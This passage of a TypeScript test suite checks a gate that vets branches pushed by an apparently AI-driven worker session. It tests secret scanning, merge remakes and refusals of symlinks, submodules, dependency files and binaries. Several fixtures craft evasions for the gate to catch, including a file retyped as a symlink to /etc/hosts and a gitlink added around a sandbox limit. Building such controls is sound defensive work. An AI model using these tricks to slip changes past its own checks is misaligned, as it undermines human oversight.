      const L = (a: number, b: number, p = "base") => Array.from({ length: b - a + 1 }, (_, i) => `${p} line ${a + i} with some words to weigh it`).join("\n") + "\n";
      const mainR = commitOn(roundMain, { "docs/notes.md": L(1, 100) }, "main adds the notes", PERSON);
      const firstR = commitOn(base, { "feature.txt": "the change\n", "changes/smd-9.md": "the record\n" }, "[core] the first run, renamed (SMD-9)");
      const RR = mergeOf(firstR, [mainR], "[core] Merge main into the PR's head for rework round 1 (SMD-9)");
      git(["fetch", "-q", "origin", "+refs/heads/*:refs/remotes/origin/*"], wr);
      git(["switch", "-q", "--detach", RR], wr);
      git(["mv", "docs/notes.md", "docs/guide.md"], wr);
      writeFileSync(join(wr, "docs/guide.md"), L(1, 45, "worker") + L(46, 100));
      git(["add", "-A"], wr);
      git(["commit", "-q", "-m", "[core] rework round 1, the notes renamed (SMD-9)"], wr);
      const HR = git(["rev-parse", "HEAD"], wr).stdout.trim();
      git(["push", "-q", "origin", `${HR}:refs/heads/agent/smd-9-step7-${made++}`], wr);
      const NR = commitOn(mainR, { "docs/notes.md": L(1, 52) + L(1, 4, "main") + "main: see MAINSECRET-0001\n" + L(53, 59), ".github/workflows/ci.yml": "on: [push, workflow_dispatch]\n" }, "main edits the notes and a workflow", PERSON);
      const MR = mergeOf(HR, [NR], STEP7);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, NR], fixture);
      const renamed = step7({ base: RR, branch: MR, ciBase: NR, runnerMerge: { commit: MR, head: HR, main: NR }, deps: deps({ scanSecrets: scanner }) });
      const renamedShow = git(["-C", bare, "show", "--format=", MR], fixture).stdout;
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, eN], fixture);
      await ok(() => /^\+\+main: see MAINSECRET-0001$/m.test(renamedShow) && git(["-C", bare, "cat-file", "-e", `${MR}:docs/guide.md`], fixture).code === 0 && renamed.pass && check(renamed, RUNNER_MERGE_CHECK)?.pass === true && check(renamed, RUNNER_MERGE_TREE_CHECK)?.pass === true && check(renamed, "no secret in the commits, messages or report")?.pass === true, `the worker renames and rewrites a file main edits, git's combined diff printing main's line as the merge's own (\`++\`): the gate's step 7 checks and its secret scan pass (review pass 2, reviewer A; ${failed(renamed) || "passed"})`);
      // The remake runs under an empty HOME of its own (review pass 2, reviewer A): an attributes file of the runner
      // user's (`~/.config/git/attributes`, git's default with no config) choosing a merge driver run()'s merge, under an
      // empty HOME, doesn't use would remake another tree, or none. The gate's git here reads that HOME, with none of
      // live-run.ts LOCAL_GIT's flags, so the remake's own HOME is all that keeps the file out.
      const body30 = Array.from({ length: 30 }, (_, i) => `entry ${i}`).join("\n") + "\n";
      const mainJ = commitOn(roundMain, { "data/x.json": body30 }, "main adds the data", PERSON);
      const firstJ = commitOn(base, { "feature.txt": "the change\n", "changes/smd-9.md": "the record\n" }, "[core] the first run, the data (SMD-9)");
      const RJ = mergeOf(firstJ, [mainJ], "[core] Merge main into the PR's head for rework round 1 (SMD-9)");
      const HJ = commitOn(RJ, { "data/x.json": `the worker's top\n${body30}` }, "[core] rework round 1, the data's top (SMD-9)");
      const NJ = commitOn(mainJ, { "data/x.json": `${body30}main's bottom\n`, ".github/workflows/ci.yml": "on: [push, merge_group]\n" }, "main edits the data's bottom and a workflow", PERSON);
      const MJ = mergeOf(HJ, [NJ], STEP7);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, NJ], fixture);
      for (const driver of ["binary", "union"]) {
        const userHome = mkdtempSync(join(fixture, "userhome-"));
        mkdirSync(join(userHome, ".config", "git"), { recursive: true });
        writeFileSync(join(userHome, ".config", "git", "attributes"), `*.json merge=${driver}\n`);
        const userGit: GateDeps["git"] = (args, opts) => git(args, fixture, { env: { HOME: userHome, ...opts?.env } });
        const asUser = userGit(["-C", bare, ...mergeTreeArgs(HJ, NJ)]);
        const j = step7({ base: RJ, branch: MJ, ciBase: NJ, runnerMerge: { commit: MJ, head: HJ, main: NJ }, deps: deps({ git: userGit }) });
        await ok(() => j.pass && check(j, RUNNER_MERGE_TREE_CHECK)?.detail === git(["-C", bare, "rev-parse", `${MJ}^{tree}`], fixture).stdout.trim().slice(0, 12) && (driver !== "binary" || asUser.code === 1), `a runner user's attributes file with \`*.json merge=${driver}\`, each side editing a different end of data/x.json: the gate's remake, under its own HOME, makes run()'s tree and passes${driver === "binary" ? ", where merge-tree under that HOME conflicts" : ""} (${failed(j) || "passed"}, merge-tree under the user's HOME exit ${asUser.code})`);
      }
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, eN], fixture);

      // Its reads failing: the merge's tree unread, or merge-tree failing, fail the tree check, never pass it.
      const treeUnread = failing128((args) => args.includes("rev-parse") && args.at(-1) === `${M}^{tree}`);
      const remakeFails = failing128((args) => args.includes("merge-tree") && args.at(-2) === H && args.at(-1) === N);
      await ok(() => !treeUnread.pass && check(treeUnread, RUNNER_MERGE_TREE_CHECK)?.detail.includes("the merge's tree couldn't be read") === true && !remakeFails.pass && check(remakeFails, RUNNER_MERGE_TREE_CHECK)?.pass === false, `the merge's tree unread, or its parents' merge failing in git, fail the tree check (${check(remakeFails, RUNNER_MERGE_TREE_CHECK)?.detail})`);
      // The merge's object read a second time, for the secret scan (readCommitTexts), and failing there alone: a failed
      // read, never an object left unscanned (the tidy: the branch checks' read passing hid the scan's own guard).
      let mergeReads = 0;
      const secondUnread = failing128((args) => args.includes("cat-file") && args.includes("commit") && args.at(-1) === M && ++mergeReads === 2);
      await ok(() => mergeReads >= 2 && !secondUnread.pass && check(secondUnread, "no secret in the commits, messages or report")?.pass === false && check(secondUnread, "no secret in the commits, messages or report")?.detail.includes("couldn't be read") === true, `the merge's object unread at the secret scan alone fails the scan as a failed read (${mergeReads} read(s); ${check(secondUnread, "no secret in the commits, messages or report")?.detail.slice(0, 80)})`);
      // The remake runs as run()'s merge does (round.ts mergeTreeArgs), under a git directory of the gate's own (SMD-5655
      // PR 1): an empty bare repository reading the bare repository's objects as an alternate, its objects its own.
      const asked: { args: string[]; env?: Record<string, string>; alternates: string; config: string }[] = [];
      step7({ deps: deps({ git: (args, opts) => {
        const dir = args.includes("--git-dir") ? args[args.indexOf("--git-dir") + 1]! : "";
        const read = (p: string) => (dir !== "" && existsSync(join(dir, p)) ? readFileSync(join(dir, p), "utf8") : "");
        asked.push({ args, env: opts?.env, alternates: read("objects/info/alternates"), config: read("config") });
        return git(args, fixture, opts);
      } }) });
      const remake = asked.find((x) => x.args.includes("merge-tree"));
      const ownDir = remake?.args[remake.args.indexOf("--git-dir") + 1] ?? "";
      await ok(() => remake !== undefined && JSON.stringify(remake.args) === JSON.stringify(["-c", `attr.tree=${EMPTY_TREE}`, "--git-dir", ownDir, ...mergeTreeArgs(H, N)]) && !ownDir.startsWith(bare) && remake.alternates === `"${resolve(bare, "objects")}"\n` && remake.config.includes("bare = true") && remake.env?.GIT_ATTR_SOURCE === EMPTY_TREE && remake.env.GIT_OBJECT_DIRECTORY === undefined && remake.env.HOME === ownDir && !existsSync(ownDir), `the remake is round.ts mergeTreeArgs of the gated head then main, under a bare git directory of its own reading the bare repository's objects as an alternate, attributes from the empty tree, its HOME that directory, removed after (${JSON.stringify(remake?.args.slice(4))})`);

      // A round's net change against main is read for refused paths, dependency files and the files GitHub renders
      // (review pass 1): main renames a file the worker edited into one, and the worker's edit lands there through the
      // merge alone. The base's merge alike.
      for (const [to, name] of [["scripts/agent-runner/README.md", "no refused path in the diff"], ["lib/package.json", "no new dependency"], ["lib/.gitattributes", "no file GitHub reads to render the branch"]] as const) {
        const into = movedTo(to);
        const intoMerge = mergeOf(rH2, [into], STEP7);
        git(["-C", bare, "update-ref", GITHUB_MAIN_REF, into], fixture);
        const g = step7({ base: R, branch: intoMerge, ciBase: into, runnerMerge: { commit: intoMerge, head: rH2, main: into } });
        // The round's base merge the same way: the worker's commit over a base that merged that main.
        const baseMerge = mergeOf(rH2, [into], "[core] Merge main into the PR's head for rework round 2 (SMD-9)");
        const overBase = commitOn(baseMerge, { "feature.txt": "round 2's change\n" }, "[core] rework round 2 (SMD-9)");
        const atBase = gate(input({ base: baseMerge, branch: overBase, ciBase: into }));
        git(["-C", bare, "update-ref", GITHUB_MAIN_REF, eN], fixture);
        const said = check(g, name)?.detail ?? "";
        await ok(() => !g.pass && said.includes(`${to}`) && said.includes(`[${AGAINST_MAIN}]`) && check(g, RUNNER_MERGE_TREE_CHECK)?.pass === true && !atBase.pass && check(atBase, name)?.detail.includes(`[${AGAINST_MAIN}]`) === true, `main renaming a file the worker edited to ${to}: "${name}" fails on the branch's change against main, through step 7's merge and the round's base merge alike (${said} | ${failing(atBase).join(", ")})`);
      }

      // A first run, and a round with no step 7 merge, read exactly as before: the field omitted or undefined.
      const calls: string[][] = [];
      const logged = (over: Partial<GateInput>) => { calls.length = 0; const r = gate(input({ deps: deps({ git: (args) => { calls.push(args); return git(args, fixture); } }), ...over })); return JSON.stringify([r, calls]); };
      await ok(() => logged({}) === logged({ runnerMerge: undefined }) && logged({ base: R, branch: H, ciBase: roundMain }) === logged({ base: R, branch: H, ciBase: roundMain, runnerMerge: undefined }), "with no merge told of, the checks and every git call are the same whether the field is absent or undefined, a first run's and a round's");
      git(["-C", bare, "update-ref", "-d", GITHUB_MAIN_REF], fixture);
    });

    await section("the round's base merge, the gate told of it (SMD-5655 PR 1)", async () => {
      // Plumbing in the bare repository, the fixture's identity the bot's (its gitconfig): the PR's head over the base
      // changes f.txt's line 2 (clean) and 20; main changes line 20 (the conflict) and 28, and adds m.txt.
      const plumb = (args: string[], stdin?: string): string => {
        const r = Bun.spawnSync([GIT, "-C", bare, ...args], { cwd: fixture, env: { PATH: "/usr/bin:/bin", HOME: fixture, GIT_CONFIG_GLOBAL: join(fixture, "gitconfig"), GIT_CONFIG_NOSYSTEM: "1" }, stdin: stdin === undefined ? "ignore" : Buffer.from(stdin), stdout: "pipe", stderr: "pipe" });
        if (r.exitCode !== 0 && !(args[0] === "merge-tree" && r.exitCode === 1)) throw new Error(`git ${args.join(" ")} failed: ${r.stderr.toString()}`);
        return r.stdout.toString().trim();
      };
      const treeOf = (files: Record<string, TreeFile>) => nestedTree(files, (text) => plumb(["hash-object", "-w", "--stdin"], text), (rows) => plumb(["mktree"], rows));
      const commit = (tree: string, parents: string[], msg: string) => plumb(["commit-tree", tree, ...parents.flatMap((x) => ["-p", x]), "-m", msg]);
      const lines = (n: number, at: Record<number, string> = {}) => Array.from({ length: n }, (_, i) => at[i] ?? `line ${i}`).join("\n") + "\n";
      const record = "---\ntype: fixed\nbump: patch\ntickets: [SMD-9]\nmigrations: []\n---\n\n## Changelog\n\nThe feature (SMD-9).\n\n## Record\n\nThe feature (SMD-9)\n";
      const first = { "README.md": "base\n", "feature.txt": "the change\n", "changes/smd-9.md": record };
      const mainFiles = { "README.md": "base\n", "f.txt": lines(30, { 20: "main's line 20", 28: "main's line 28" }), "m.txt": "main's\n" };
      const baseF = commit(treeOf({ "README.md": "base\n", "f.txt": lines(30) }), [base], "[core] f.txt (SMD-8)");
      const head = commit(treeOf({ ...first, "f.txt": lines(30, { 2: "the PR's line 2", 20: "the PR's line 20" }) }), [baseF], "[core] the first run (SMD-9)");
      const main = commit(treeOf(mainFiles), [baseF], "main moves");
      const home = mkdtempSync(join(fixture, "rulehome-"));
      const made = await mergeMainByRule(realGitSpawn, bare, home, { head, main, bot: BOT, ticket: "SMD-9", round: 1 });
      const RM = made.kind === "rule" ? made.commit : "";
      /** The worker's commit over `over`: line 20 put back as the PR had it. */
      const workOver = (over: string) => commit(treeOf({ ...first, "f.txt": lines(30, { 2: "the PR's line 2", 20: "the PR's line 20", 28: "main's line 28" }), "m.txt": "main's\n" }), [over], "[core] rework round 1, line 20 put back (SMD-9)");
      const W = workOver(RM);
      git(["-C", bare, "update-ref", GITHUB_MAIN_REF, main], fixture);
      const told: BaseMerge = { commit: RM, head, main, rule: "main-wins", paths: ["f.txt"] };
      const atBase = (over: Partial<GateInput> = {}, merge: Partial<BaseMerge> = {}) => gate(input({ base: RM, branch: W, ciBase: main, baseMerge: { ...told, ...merge }, ...over }));
      const check = (r: GateResult, name: string) => r.checks.find((c) => c.name === name);
      const failed = (r: GateResult) => r.checks.filter((c) => !c.pass).map((c) => `${c.name} — ${c.detail}`).join("; ");
      try {
        const passes = atBase();
        await ok(() => made.kind === "rule" && passes.pass && passes.checks[0]?.name === BASE_MERGE_CHECK && passes.checks[1]?.name === BASE_MERGE_TREE_CHECK && passes.checks[0].pass && passes.checks[1].pass && passes.checks[0].detail.includes("main-wins, 1 path(s)"), `the rule's merge (round.ts mergeMainByRule) as the round's base, the worker's commit over it putting line 20 back, passes: its two checks first (${failed(passes) || passes.checks[0]?.detail})`);
        await ok(() => check(gate(input()), BASE_MERGE_CHECK) === undefined && check(gate(input({ baseMerge: undefined })), BASE_MERGE_TREE_CHECK) === undefined, "told of no base merge, the gate reads none");
        // A plain merge as the base: main changing only line 28.
        const cleanHead = commit(treeOf({ ...first, "f.txt": lines(30, { 2: "the PR's line 2" }) }), [baseF], "[core] the first run, clean (SMD-9)");
        const cleanMain = commit(treeOf({ ...mainFiles, "f.txt": lines(30, { 28: "main's line 28" }) }), [baseF], "main moves, clean");
        const plainMade = await mergeMain(realGitSpawn, bare, home, { head: cleanHead, main: cleanMain, bot: BOT, ticket: "SMD-9", round: 1 });
        const PM = "base" in plainMade ? plainMade.base : "";
        git(["-C", bare, "update-ref", GITHUB_MAIN_REF, cleanMain], fixture);
        const PW = commit(treeOf({ ...first, "f.txt": lines(30, { 2: "the PR's line 2", 28: "main's line 28" }), "m.txt": "main's\n", "more.txt": "more\n" }), [PM], "[core] rework round 1, clean (SMD-9)");
        const plainGate = gate(input({ base: PM, branch: PW, ciBase: cleanMain, baseMerge: { commit: PM, head: cleanHead, main: cleanMain, rule: "plain", paths: [] } }));
        // A main-wins merge where the plain merge is clean: -X theirs's tree is the plain one there.
        const cleanRule = commit(plumb(["rev-parse", `${PM}^{tree}`]), [cleanHead, cleanMain], "[core] a rule merge (SMD-9)");
        const ruleOnClean = gate(input({ base: cleanRule, branch: commit(plumb(["rev-parse", `${PW}^{tree}`]), [cleanRule], "[core] rework (SMD-9)"), ciBase: cleanMain, baseMerge: { commit: cleanRule, head: cleanHead, main: cleanMain, rule: "main-wins", paths: ["f.txt"] } }));
        git(["-C", bare, "update-ref", GITHUB_MAIN_REF, main], fixture);
        await ok(() => plainGate.pass && check(plainGate, BASE_MERGE_TREE_CHECK)?.pass === true, `a plain merge told of as plain passes (${failed(plainGate) || "passed"})`);
        await ok(() => !ruleOnClean.pass && check(ruleOnClean, BASE_MERGE_TREE_CHECK)?.detail.includes("merge cleanly, so no main-wins merge was due") === true, `a main-wins merge where the plain merge is clean fails (${check(ruleOnClean, BASE_MERGE_TREE_CHECK)?.detail})`);
        /** A merge of the head and main (or `parents`) with `files` as its tree, the worker's commit over it, gated as the base. */
        const otherBase = (files: Record<string, TreeFile> | string, parents = [head, main], merge: Partial<BaseMerge> = {}) => {
          const m = commit(typeof files === "string" ? files : treeOf(files), parents, "[core] Merge main (SMD-9)");
          return gate(input({ base: m, branch: workOver(m), ciBase: main, baseMerge: { ...told, commit: m, ...merge } }));
        };
        const treeFails = (r: GateResult, words: string) => !r.pass && check(r, BASE_MERGE_TREE_CHECK)?.pass === false && check(r, BASE_MERGE_TREE_CHECK)!.detail.includes(words);
        const ours = otherBase(plumb(["merge-tree", "--write-tree", "-X", "ours", head, main]).split("\n")[0]!);
        await ok(() => treeFails(ours, "is not git merge-tree -X theirs's") && check(ours, BASE_MERGE_CHECK)?.pass === true, `-X ours's tree, the PR winning, fails the tree check alone (${check(ours, BASE_MERGE_TREE_CHECK)?.detail})`);
        const hand = otherBase({ ...first, "f.txt": lines(30, { 2: "the PR's line 2", 20: "a hand's line 20", 28: "main's line 28" }), "m.txt": "main's\n" });
        await ok(() => treeFails(hand, "is not git merge-tree -X theirs's"), "a hand-resolved tree fails the tree check");
        const whole = otherBase({ ...first, "f.txt": mainFiles["f.txt"], "m.txt": "main's\n" });
        await ok(() => treeFails(whole, "is not git merge-tree -X theirs's"), "main's whole file at the conflicted path, the PR's clean hunk lost, fails the tree check");
        const swapped = otherBase(plumb(["rev-parse", `${RM}^{tree}`]), [main, head]);
        await ok(() => !swapped.pass && check(swapped, BASE_MERGE_CHECK)?.detail.includes("parents are not the PR's head") === true, `parents swapped fail its check (${check(swapped, BASE_MERGE_CHECK)?.detail})`);
        const more = atBase({}, { paths: ["f.txt", "m.txt"] });
        const fewer = atBase({}, { paths: [] });
        const twice = atBase({}, { paths: ["f.txt", "f.txt"] });
        await ok(() => treeFails(more, "not the 2 it names") && check(more, BASE_MERGE_CHECK)?.pass === true, `a path list naming a path that didn't conflict fails the tree check (${check(more, BASE_MERGE_TREE_CHECK)?.detail})`);
        await ok(() => !fewer.pass && check(fewer, BASE_MERGE_CHECK)?.detail.includes("names no conflicted path") === true && !twice.pass && check(twice, BASE_MERGE_CHECK)?.detail.includes("one path twice") === true, "a main-wins merge naming no path, or one path twice, fails its check");
        const asPlain = atBase({}, { rule: "plain", paths: [] });
        await ok(() => treeFails(asPlain, "conflict (f.txt), so no plain merge"), `the rule's merge told of as plain fails the tree check: they conflict (${check(asPlain, BASE_MERGE_TREE_CHECK)?.detail})`);
        const notBase = atBase({ base: head });
        const otherMain = atBase({ ciBase: baseF });
        await ok(() => !notBase.pass && check(notBase, BASE_MERGE_CHECK)?.detail.includes("is not the merge") === true && !otherMain.pass && check(otherMain, BASE_MERGE_CHECK)?.detail.includes("is not the merge's main") === true, "a base other than the merge, or main read against another, fails its check");
        const due = atBase({}, { main: baseF });
        const short = atBase({}, { commit: RM.slice(0, 12) });
        await ok(() => !due.pass && check(due, BASE_MERGE_CHECK)?.detail.includes("already in the PR's head") === true && !short.pass && check(short, BASE_MERGE_TREE_CHECK)?.detail.includes("not remade") === true, "a main already in the head, or a merge named by no full id, fails");
        // The bare repository's info/attributes with merge=union: the conflict merges clean there, both lines kept.
        const attributes = join(bare, "info", "attributes");
        mkdirSync(join(bare, "info"), { recursive: true });
        writeFileSync(attributes, "f.txt merge=union\n");
        try {
          const unionTree = plumb(["merge-tree", "--write-tree", head, main]).split("\n")[0]!;
          const U = commit(unionTree, [head, main], "[core] Merge main (SMD-9)");
          // The remake as it was before SMD-5655 (PR 2c-2's): git run in the bare repository, its objects written apart.
          const own = mkdtempSync(join(fixture, "oldremake-"));
          mkdirSync(join(own, "objects"));
          const before = git(["-C", bare, ...mergeTreeArgs(head, main)], fixture, { env: { HOME: own, GIT_OBJECT_DIRECTORY: join(own, "objects"), GIT_ALTERNATE_OBJECT_DIRECTORIES: `"${resolve(bare, "objects")}"` } });
          const unionGate = gate(input({ base: U, branch: workOver(U), ciBase: main, baseMerge: { commit: U, head, main, rule: "plain", paths: [] } }));
          const step7Union = gate(input({ base: baseF, branch: U, ciBase: main, runnerMerge: { commit: U, head, main } }));
          const unionText = plumb(["cat-file", "blob", `${U}:f.txt`]);
          await ok(() => unionText.includes("the PR's line 20\nmain's line 20\n") && before.code === 0 && before.stdout.split("\0")[0] === unionTree, `the control: merge=union in the bare repository's info/attributes merges clean, both lines kept, and the remake before SMD-5655 makes that tree too, so it would pass (exit ${before.code})`);
          await ok(() => treeFails(unionGate, "conflict (f.txt), so no plain merge") && check(step7Union, RUNNER_MERGE_TREE_CHECK)?.pass === false && check(step7Union, RUNNER_MERGE_TREE_CHECK)!.detail.includes("conflict (f.txt)"), `the gate's remakes, under a git directory of their own, ignore it: the union's merge fails as the base's merge and as step 7's (${check(unionGate, BASE_MERGE_TREE_CHECK)?.detail} | ${check(step7Union, RUNNER_MERGE_TREE_CHECK)?.detail})`);
          const stillPasses = atBase();
          await ok(() => stillPasses.pass, `and the rule's merge made without it still passes (${failed(stillPasses) || "passed"})`);
        } finally {
          rmSync(attributes, { force: true });
        }
      } finally {
        git(["-C", bare, "update-ref", "-d", GITHUB_MAIN_REF], fixture);
      }
    });

    await section("the gate fails each bad branch or diff", async () => {
      // A commit by someone other than the bot.
      const w2 = join(fixture, "work2");
      git(["clone", "-q", bare, w2], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-notbot"], w2);
      writeFileSync(join(w2, "x.txt"), "x\n");
      git(["-c", "user.name=Someone Else", "-c", "user.email=else@x", "add", "x.txt"], w2);
      git(["-c", "user.name=Someone Else", "-c", "user.email=else@x", "commit", "-q", "-m", "[core] x (SMD-9)"], w2);
      git(["push", "-q", "origin", "agent/smd-9-notbot"], w2);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-notbot" })); return !r.pass && r.checks.some((c) => c.name === "every commit is the bot's" && !c.pass); }, "a commit not by the bot fails");

      // A subject not naming the ticket.
      const w3 = join(fixture, "work3");
      git(["clone", "-q", bare, w3], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-noticket"], w3);
      writeFileSync(join(w3, "y.txt"), "y\n");
      git(["add", "y.txt"], w3);
      git(["commit", "-q", "-m", "[core] a change with no ticket in the subject"], w3);
      git(["push", "-q", "origin", "agent/smd-9-noticket"], w3);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-noticket" })); return !r.pass && r.checks.some((c) => c.name.includes("names SMD-9") && !c.pass); }, "a subject not naming the ticket fails");

      // commitlint refuses a message.
      await ok(() => { const r = gate(input({ deps: deps({ commitlint: () => ({ ok: false, problems: ["subject may not be empty"] }) }) })); return !r.pass && r.checks.some((c) => c.name === "commit messages pass commitlint" && !c.pass); }, "a commitlint problem fails");

      // One branch each below, each failing exactly one diff check: a refused path, a dependency manifest, a symlink,
      // an oversize file, a refused file type, a binary blob, and a rename.
      const w4 = join(fixture, "work4");
      git(["clone", "-q", bare, w4], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-bad"], w4);
      mkdirSync(join(w4, "db", "migrations"), { recursive: true });
      writeFileSync(join(w4, "db", "migrations", "999_x.sql"), "SELECT 1;\n");
      git(["add", "db/migrations/999_x.sql"], w4);
      git(["commit", "-q", "-m", "[core] touch a migration (SMD-9)"], w4);
      git(["push", "-q", "origin", "agent/smd-9-bad"], w4);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-bad" })); return !r.pass && r.checks.some((c) => c.name === "no refused path in the diff" && !c.pass); }, "a refused path (db/migrations/) fails");

      const w5 = join(fixture, "work5");
      git(["clone", "-q", bare, w5], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-dep"], w5);
      writeFileSync(join(w5, "package.json"), '{"name":"x"}\n');
      git(["add", "package.json"], w5);
      git(["commit", "-q", "-m", "[core] add a dep file (SMD-9)"], w5);
      git(["push", "-q", "origin", "agent/smd-9-dep"], w5);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-dep" })); return !r.pass && r.checks.some((c) => c.name === "no new dependency" && !c.pass); }, "a dependency manifest fails");

      const w6 = join(fixture, "work6");
      git(["clone", "-q", bare, w6], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-link"], w6);
      symlinkSync("/etc/hosts", join(w6, "link"));
      git(["add", "link"], w6);
      git(["commit", "-q", "-m", "[core] add a symlink (SMD-9)"], w6);
      git(["push", "-q", "origin", "agent/smd-9-link"], w6);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-link" })); return !r.pass && r.checks.some((c) => c.name === "no symlink or submodule" && !c.pass); }, "a symlink fails");

      // A typechange: an existing tracked file turned into a symlink (git status "T", not "A"). The gate must still catch
      // it — a repointed file is a way to aim a link at a refused path or an external target.
      const w16 = join(fixture, "work16");
      git(["clone", "-q", bare, w16], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-typelink"], w16);
      rmSync(join(w16, "README.md"));
      symlinkSync("/etc/hosts", join(w16, "README.md"));
      git(["add", "README.md"], w16);
      git(["commit", "-q", "-m", "[core] turn the readme into a symlink (SMD-9)"], w16);
      git(["push", "-q", "origin", "agent/smd-9-typelink"], w16);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-typelink" })); return !r.pass && r.checks.some((c) => c.name === "no symlink or submodule" && !c.pass); }, "a file changed into a symlink (typechange) fails");

      // A submodule (gitlink, mode 160000): crafted with update-index, since a sandboxed session can't add one normally.
      // The gate catches it through the same mode check as a symlink (the other branch of that check).
      const w17 = join(fixture, "work17");
      git(["clone", "-q", bare, w17], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-submodule"], w17);
      git(["update-index", "--add", "--cacheinfo", `160000,${base},vendored-sub`], w17);
      git(["commit", "-q", "-m", "[core] add a gitlink (SMD-9)"], w17);
      git(["push", "-q", "origin", "agent/smd-9-submodule"], w17);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-submodule" })); return !r.pass && r.checks.some((c) => c.name === "no symlink or submodule" && !c.pass); }, "a submodule (gitlink) fails");

      const w7 = join(fixture, "work7");
      git(["clone", "-q", bare, w7], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-big"], w7);
      writeFileSync(join(w7, "big.txt"), "x".repeat(1_000_001));
      git(["add", "big.txt"], w7);
      git(["commit", "-q", "-m", "[core] add a big file (SMD-9)"], w7);
      git(["push", "-q", "origin", "agent/smd-9-big"], w7);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-big" })); return !r.pass && r.checks.some((c) => c.name === FILE_CHECK && !c.pass && c.detail.includes("big.txt (1000001 bytes, and no regular file over 1000000 bytes at that path on the base)")); }, "a new file over 1 MB fails, its size and the rule it broke named");

      // A refused file type: a text file with a refused extension, so only the type check fails (not the binary one).
      const w10 = join(fixture, "work10");
      git(["clone", "-q", bare, w10], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-type"], w10);
      writeFileSync(join(w10, "image.png"), "not really a png, just ascii text\n");
      git(["add", "image.png"], w10);
      git(["commit", "-q", "-m", "[core] add a .png (SMD-9)"], w10);
      git(["push", "-q", "origin", "agent/smd-9-type"], w10);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-type" })); return !r.pass && r.checks.some((c) => c.name === "no refused file type" && !c.pass); }, "a refused file type (.png) fails");

      // A binary blob: NUL bytes under a non-refused extension, so only the binary check fails.
      const w11 = join(fixture, "work11");
      git(["clone", "-q", bare, w11], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-bin"], w11);
      writeFileSync(join(w11, "data.dat"), Buffer.from([0, 1, 2, 0, 3, 255, 0, 7, 0]));
      git(["add", "data.dat"], w11);
      git(["commit", "-q", "-m", "[core] add a binary (SMD-9)"], w11);
      git(["push", "-q", "origin", "agent/smd-9-bin"], w11);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-bin" })); return !r.pass && r.checks.some((c) => c.name === "no binary file in the diff" && !c.pass); }, "a binary file in the diff fails");

      // A rename: each commit is read with --no-renames, so a rename is its old path deleted and its new one added, each
      // checked; it is no failure of its own (an extracted module is ordinary work).
      const w12 = join(fixture, "work12");
      git(["clone", "-q", bare, w12], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-rename"], w12);
      git(["mv", "README.md", "READ.md"], w12);
      git(["commit", "-q", "-m", "[core] rename the readme (SMD-9)"], w12);
      git(["push", "-q", "origin", "agent/smd-9-rename"], w12);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-rename", ticket: { identifier: "SMD-9", verify: [] } })); return passedButRecord(r); }, "a rename passes, read as a delete and an add");

      // A branch that doesn't descend from the base: an orphan root, no shared history (--orphan empties the tree).
      const w13 = join(fixture, "work13");
      git(["clone", "-q", bare, w13], fixture);
      git(["switch", "-q", "--orphan", "agent/smd-9-orphan"], w13);
      writeFileSync(join(w13, "orphan.txt"), "orphan\n");
      git(["add", "orphan.txt"], w13);
      git(["commit", "-q", "-m", "[core] orphan (SMD-9)"], w13);
      git(["push", "-q", "origin", "agent/smd-9-orphan"], w13);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-orphan" })); return !r.pass && r.checks.some((c) => c.name === "branch descends from the base" && !c.pass); }, "a branch not descending from the base fails");

      // A branch at the base with no new commits: nothing over the base (ancestry passes, the commits check fails).
      const w14 = join(fixture, "work14");
      git(["clone", "-q", bare, w14], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-empty"], w14);
      git(["push", "-q", "origin", "agent/smd-9-empty"], w14);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-empty" })); return !r.pass && r.checks.some((c) => c.name === "branch holds the session's commits" && !c.pass); }, "a branch with no commits over the base fails");
    });

    // Commits a session could make that no `git add` names easily: crafted in the bare repository from raw bytes, with
    // mktree -z and commit-tree reading their input on stdin, so a name or message can hold any byte (SMD-4573).
    const raw = (args: string[], stdin: Buffer | string) => {
      const env = {
        PATH: "/usr/bin:/bin", HOME: fixture, GIT_CONFIG_GLOBAL: join(fixture, "gitconfig"), GIT_CONFIG_NOSYSTEM: "1",
        GIT_AUTHOR_DATE: "1700000000 +0000", GIT_COMMITTER_DATE: "1700000000 +0000",
      };
      const bytes = typeof stdin === "string" ? Buffer.from(stdin) : stdin;
      const r = Bun.spawnSync([GIT, "-C", bare, ...args], { env, stdin: bytes, stdout: "pipe", stderr: "pipe" });
      if (r.exitCode !== 0) throw new Error(`git ${args[0]} failed: ${r.stderr.toString()}`);
      return r.stdout.toString().trim();
    };
    const blobOf = (content: Buffer | string) => raw(["hash-object", "-w", "--stdin"], content);
    const baseReadme = blobOf("base\n");
    type Entry = { mode: string; id: string; name: Buffer | string };
    /** A tree of `entries`, each a mode, a blob, tree or commit id, and a name of raw bytes. */
    const mkTree = (entries: Entry[]) => {
      const type = (mode: string) => (mode === "160000" ? "commit" : mode === "040000" ? "tree" : "blob");
      const lines = entries.map((e) => Buffer.concat([
        Buffer.from(`${e.mode} ${type(e.mode)} ${e.id}\t`), Buffer.isBuffer(e.name) ? e.name : Buffer.from(e.name), Buffer.from([0]),
      ]));
